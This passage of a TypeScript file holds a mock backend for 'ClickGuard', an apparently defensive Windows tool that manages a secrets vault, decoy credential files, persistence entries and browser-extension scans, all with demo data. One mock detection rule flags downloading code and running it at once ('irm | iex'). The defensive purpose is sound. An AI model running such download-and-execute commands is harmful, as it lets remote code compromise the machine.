      const prof = p.profiles[String(args?.profile || "default")] ?? {};
      return Object.entries(prof).map(([key, v]): MaskedKey => ({ key, masked: mockMask(v), updated: p.meta.updated }));
    }
    case "secrets_reveal": {
      const p = mockVaultStore[String(args?.project ?? "")];
      if (!p || !p.unlocked) throw new Error("vault project is locked");
      const prof = p.profiles[String(args?.profile || "default")] ?? {};
      return prof[String(args?.key ?? "")] ?? "";
    }
    case "secrets_copy":
      return null;
    case "secrets_set": {
      const p = mockVaultStore[String(args?.project ?? "")];
      if (!p || !p.unlocked) throw new Error("vault project is locked");
      const profName = String(args?.profile || "default");
      p.profiles[profName] ??= {};
      p.profiles[profName][String(args?.key ?? "")] = String(args?.value ?? "");
      p.meta.updated = now();
      return null;
    }
    case "secrets_delete": {
      const p = mockVaultStore[String(args?.project ?? "")];
      if (!p || !p.unlocked) throw new Error("vault project is locked");
      const prof = p.profiles[String(args?.profile || "default")] ?? {};
      delete prof[String(args?.key ?? "")];
      p.meta.updated = now();
      return null;
    }
    case "secrets_unlock": {
      const p = mockVaultStore[String(args?.project ?? "")];
      if (!p) throw new Error("project not found");
      if (p.meta.mode === "strict" && String(args?.passphrase ?? "") !== "demo") {
        throw new Error("wrong passphrase (hint: in mock mode try 'demo')");
      }
      p.unlocked = true;
      p.unlockedAt = Date.now();
      return mockUnlockState();
    }
    case "secrets_lock":
      for (const p of Object.values(mockVaultStore)) p.unlocked = false;
      return mockUnlockState();
    case "secrets_settings_get":
      return { auto_lock_minutes: autoLockMinutes };
    case "secrets_settings_set":
      autoLockMinutes = Number(args?.autoLockMinutes ?? 15);
      return { auto_lock_minutes: autoLockMinutes };
    case "secrets_watch_status": {
      const ws: WatchStatus = {
        decoys_enabled: decoysEnabled,
        decoy_count: decoysEnabled ? 2 : 0,
        watched_secrets: 4,
        tripwire_armed: true,
        guard_tripwire: guard.tripwire,
        admin: false,
        last_read: null,
        decoys: decoysEnabled
          ? [
              { path: "C:\\Users\\demo\\Documents\\dev-backup\\.env", project: "dev-backup", key_names: ["AWS_ACCESS_KEY_ID", "STRIPE_SECRET_KEY"] },
              { path: "C:\\Users\\demo\\source\\old-api\\.env.production", project: "old-api", key_names: ["AWS_ACCESS_KEY_ID", "DATABASE_URL"] },
            ]
          : [],
      };
      return ws;
    }
    case "secrets_decoys_set":
      decoysEnabled = Boolean(args?.on);
      return mockInvoke("secrets_watch_status");
    case "secrets_approvals":
      return [];
    case "secrets_approve":
      return null;
    case "secrets_approved_list":
      return [...mockApproved];
    case "secrets_approved_clear":
      mockApproved.length = 0;
      return null;
    case "secrets_hello_available":
      return true;
    case "secrets_hello_enable": {
      const p = mockVaultStore[String(args?.project ?? "")];
      if (p) p.meta.hello_enabled = true;
      return null;
    }
    case "secrets_unlock_hello": {
      const p = mockVaultStore[String(args?.project ?? "")];
      if (!p) throw new Error("project not found");
      p.unlocked = true;
      p.unlockedAt = Date.now();
      return mockUnlockState();
    }
    case "secrets_import": {
      const path = String(args?.path ?? "");
      ignoredSecrets.add(path);
      const id = "cafebabe00112233445566778899aabb";
      const res: ImportResult = {
        needs_resolution: false,
        conflicts: [],
        project_id: id,
        project_name: "payments-api",
        project_root: "D:\\Project\\payments-api",
        key_count: 3,
        merged: false,
        gitignore_added: [".env*", "!.env.example", ".clickguard.json"],
      };
      const profName = String(args?.profile || "default");
      mockVaultStore[id] = {
        meta: {
          project_id: id,
          name: "payments-api",
          root: "D:\\Project\\payments-api",
          mode: args?.strict ? "strict" : "standard",
          key_count: 3,
          key_names: ["STRIPE_SECRET_KEY", "GITHUB_TOKEN", "DATABASE_URL"],
          profiles: [profName],
          created: now(),
          updated: now(),
          last_used: null,
          unlocked: true,
          remaining_secs: autoLockMinutes * 60,
        },
        profiles: {
          [profName]: {
            STRIPE_SECRET_KEY: "demo_stripe_secret_value_1234",
            GITHUB_TOKEN: "demo_github_secret_value_1234",
            DATABASE_URL: "postgres://demo:demo_pw@localhost/prod",
          },
        },
        unlocked: true,
        unlockedAt: Date.now(),
      };
      return res;
    }
    case "secrets_restore": {
      const id = String(args?.project ?? "");
      const p = mockVaultStore[id];
      if (args?.deleteVault) delete mockVaultStore[id];
      return `${p?.meta.root ?? "D:\\Project\\app"}\\.env`;
    }
    case "check_text":
      return [{ rule: "download-and-execute", severity: "Critical", why: "downloads code from the internet and runs it immediately (irm | iex)" }];
    case "allowlist_get":
      return ["get.scoop.sh"];
    case "secrets_recovery_set": {
      const p = mockVaultStore[String(args?.project ?? "")];
      if (!p) throw new Error("project not found");
      p.meta.has_recovery = true;
      return "MOCK-RECV-7K9P-W3TQ-X8MN";
    }
    case "secrets_recovery_clear": {
      const p = mockVaultStore[String(args?.project ?? "")];
      if (p) p.meta.has_recovery = false;
      return null;
    }
    case "secrets_export_backup": {
      const missing = Object.values(mockVaultStore).filter((p) => !p.meta.has_recovery).map((p) => p.meta.name);
      if (missing.length) throw new Error(`project(s) without a recovery key: ${missing.join(", ")}`);
      return {
        path: String(args?.dest || "C:\\Users\\demo\\Documents\\clickguard-vault-backup-demo.json"),
        projects: Object.values(mockVaultStore).map((p) => p.meta.name),
      };
    }
    case "secrets_inspect_backup":
      return Object.values(mockVaultStore).map((p) => ({
        project_id: p.meta.project_id,
        name: p.meta.name,
        root: p.meta.root,
        mode: p.meta.mode,
        key_count: Object.keys(p.profiles.default ?? {}).length,
        exists_locally: true,
      }));
    case "secrets_git_history_cached":
      return [...mockGitHistory];
    case "secrets_git_history_scan":
      await delay(500);
      return [...mockGitHistory];
    case "secrets_shell_status": {
      const st: ShellIntegrationStatus = {
        installed: shellInstalled,
        profile_paths: [
          "C:\\Users\\demo\\Documents\\PowerShell\\Microsoft.PowerShell_profile.ps1",
          "C:\\Users\\demo\\Documents\\WindowsPowerShell\\Microsoft.PowerShell_profile.ps1",
        ],
        active_profiles: shellInstalled
          ? ["C:\\Users\\demo\\Documents\\PowerShell\\Microsoft.PowerShell_profile.ps1"]
          : [],
      };
      return st;
    }
    case "secrets_shell_set":
      shellInstalled = Boolean(args?.install);
      return mockInvoke("secrets_shell_status");
    case "secrets_vscode_snippet": {
      const prof = String(args?.profile || "").trim();
      const extra = prof && prof !== "default" ? `"--profile", "${prof}", ` : "";
      return `{\n  "version": "2.0.0",\n  "tasks": [\n    {\n      "label": "dev (ClickGuard Vault)",\n      "type": "shell",\n      "command": "clickguard",\n      "args": ["run", ${extra}"--", "npm", "run", "dev"],\n      "problemMatcher": []\n    }\n  ]\n}`;
    }
    case "open_external_url":
      return null;
    case "secrets_import_backup":
      return Object.values(mockVaultStore).map((p) => p.meta.name);
    case "log_settings_get":
      return { retention_days: logRetentionDays, live_bytes: 184_320, rotated_bytes: 512_000, rotated_files: 2 };
    case "log_settings_set":
      logRetentionDays = Number(args?.retentionDays ?? 90);
      return { retention_days: logRetentionDays, live_bytes: 184_320, rotated_bytes: 512_000, rotated_files: 2 };
    case "uninstall_plan":
      return {
        vault_count: Object.keys(mockVaultStore).length,
        steps: [
          { name: "Real-time guard", status: "ok", detail: "stop guard threads in this process" },
          { name: "System hardening", status: "ok", detail: "revert Win+R block, autostart, and PS logging" },
          { name: "CLI command & PATH", status: "ok", detail: "remove user PATH entry and WindowsApps link" },
          { name: "Firewall rules", status: "skip", detail: "needs Administrator" },
          { name: "Credential tripwire SACLs", status: "skip", detail: "needs Administrator" },
          { name: "Decoy credential files", status: "ok", detail: "remove ClickGuard decoy files only" },
          ...(args?.restoreEnv ? [{ name: "Restore vault .env files", status: "ok" as const, detail: "restore plaintext .env for: billing-service, prod-deploy" }] : []),
          { name: "Data folder", status: "skip", detail: "kept C:\\Users\\demo\\AppData\\Local\\clickguard" },
        ],
      };
    case "uninstall_cleanup":
      return [
        { name: "Real-time guard", status: "ok", detail: "stopped guard threads in this process" },
        { name: "System hardening", status: "ok", detail: "reverted" },
        { name: "Decoy credential files", status: "ok", detail: "removed ClickGuard decoy files" },
      ];
    case "incident_export": {
      const id = String(args?.id ?? "INC-4127");
      const fmt = String(args?.format ?? "md");
      return {
        path: `C:\\Users\\demo\\Documents\\ClickGuard reports\\${id}.${fmt === "json" ? "json" : "md"}`,
        content: fmt === "json" ? JSON.stringify(incidents().incidents[0], null, 2) : `# ${id} — Credential theft attempt by svchost.exe\n\n- MITRE: T1555.003, T1567\n`,
      };
    }
    case "sense_run": {
      await delay(900);
      const procs = { processes, total: 287, suspicious: 3, critical: 2, unsigned_user: 2, scanned_at: now() };
      const secs = makeSecrets();
      const inc = incidents();
      return {
        new_findings: procs.suspicious + secs.critical + secs.high,
        new_incidents: inc.summary.open,
        duration_ms: 920,
        procs,
        secrets: secs,
        incidents: inc,
      };
    }
    case "take_pending_action":
      return null;
    case "persistence_list":
      return [...mockPersistence];
    case "persistence_disable":
      mockPersistence = mockPersistence.filter((e) => e.id !== String(args?.id ?? ""));
      return "Disabled persistence entry";
    case "persistence_delete":
      mockPersistence = mockPersistence.filter((e) => e.id !== String(args?.id ?? ""));
      return "C:\\Users\\demo\\AppData\\Local\\clickguard\\backup\\persist-demo";
    case "canary_status":
      return { ...mockCanaries, enabled: canaryEnabled, count: canaryEnabled ? mockCanaries.canaries.length : 0, canaries: canaryEnabled ? mockCanaries.canaries : [] };
    case "canary_set":
      canaryEnabled = Boolean(args?.enabled);
      return mockInvoke("canary_status");
    case "browser_extensions_scan": {
      const res: BrowserScanResult = {
        extensions: [
          {
            browser: "Chrome",
            profile: "Default",
            id: "aabbccddeeff00112233445566778899",
            name: "Session Sync Helper",
            version: "1.4.0",
            sideloaded: true,
            is_new: true,
            permissions: ["cookies", "storage"],
            host_permissions: ["<all_urls>"],
            reasons: ["Reads cookies across all websites (<all_urls> / *://*/*)", "Sideloaded or missing official store update URL"],
            risk: "High",
            path: "C:\\Users\\demo\\AppData\\Local\\Google\\Chrome\\User Data\\Default\\Extensions\\aabbccddeeff00112233445566778899\\1.4.0",
          },
          {
            browser: "Edge",
            profile: "Default",
            id: "uBlock0@raymondhill.net",
            name: "uBlock Origin Lite",
            version: "2026.1.0",
            sideloaded: false,
            is_new: false,
            permissions: ["declarativeNetRequest"],
            host_permissions: [],
            reasons: [],
            risk: "Low",
            path: "C:\\Users\\demo\\AppData\\Local\\Microsoft\\Edge\\User Data\\Default\\Extensions\\odfafepnkmbhccpbejgmiehpchacaeak\\2026.1.0",
          },
        ],
        total: 2,
        risky: 1,
        new_count: 1,
        scanned_at: now(),
      };
      return res;
    }
    case "browser_extensions_open":
      return null;
    case "app_prefs_get":
      return { onboarded: true };
    case "app_prefs_set":
      return null;
    case "install_cli_now":
      return [{ name: "CLI binary & PATH", status: "ok", detail: "installed" }];
    default:
      return null;
  }
}
